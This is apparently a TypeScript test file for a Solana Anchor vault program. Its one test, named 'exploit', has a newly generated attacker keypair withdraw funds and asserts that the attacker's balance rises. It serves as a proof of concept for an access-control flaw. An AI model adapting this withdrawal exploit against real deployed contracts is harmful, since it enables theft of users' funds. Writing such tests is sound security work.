import * as anchor from "@coral-xyz/anchor";
import { BN, Program } from "@coral-xyz/anchor";
import { Connection, Keypair, PublicKey } from "@solana/web3.js";
import { assert } from "chai";
const provider = anchor.AnchorProvider.env();
const program = anchor.workspace.Vault as Program<any>;
const admin = Keypair.generate();
const attacker = Keypair.generate();
async function asAdmin(b: any) { await b.signers([admin]).rpc(); }
it("exploit", async () => {
  await asAdmin(program.methods.setFee(10_000).accounts({ admin: admin.publicKey }));
  await program.methods.withdraw(new BN(1)).accounts({ recipient: attacker.publicKey }).signers([attacker]).rpc();
  assert.isAbove(await provider.connection.getBalance(attacker.publicKey), 0);
});
